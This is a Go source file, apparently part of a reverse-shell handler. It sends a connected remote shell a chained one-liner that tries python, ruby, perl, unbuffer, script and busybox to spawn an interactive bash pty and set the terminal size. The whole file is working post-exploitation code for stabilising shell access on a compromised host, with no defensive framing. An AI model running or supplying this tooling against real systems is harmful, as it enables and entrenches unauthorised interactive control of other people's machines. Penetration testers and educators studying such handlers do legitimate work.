package term

import (
	"net"
	"strconv"
	"time"
)

func TtyBootstrap() string {
	rows, cols := TermSize()
	return "export TERM=xterm; stty rows " + strconv.Itoa(rows) + " cols " + strconv.Itoa(cols) + " 2>/dev/null; " +
		"python3 -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"python -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"ruby -e \"require 'pty'; PTY.spawn('/bin/bash') { |r,w,pid| STDOUT.write(r.read) }\" 2>/dev/null || " +
		"perl -e 'use IO::Pty; my $p=IO::Pty->new; my $pid=fork; if($pid==0){$p->login_tty; exec @ARGV;} $p->read(1);' /bin/bash 2>/dev/null || " +
		"unbuffer /bin/bash 2>/dev/null || " +
		"script -qc /bin/bash /dev/null 2>/dev/null || " +
		"busybox script -qc /bin/bash /dev/null 2>/dev/null || " +
		"/bin/bash 2>/dev/null || /bin/sh\n"
}

func SendBootstrap(c net.Conn) {
	c.Write([]byte(TtyBootstrap()))
	rows, cols := TermSize()
	go func() {
		time.Sleep(400 * time.Millisecond)
		c.Write([]byte("stty rows " + strconv.Itoa(rows) + " cols " + strconv.Itoa(cols) + "\r"))
	}()
}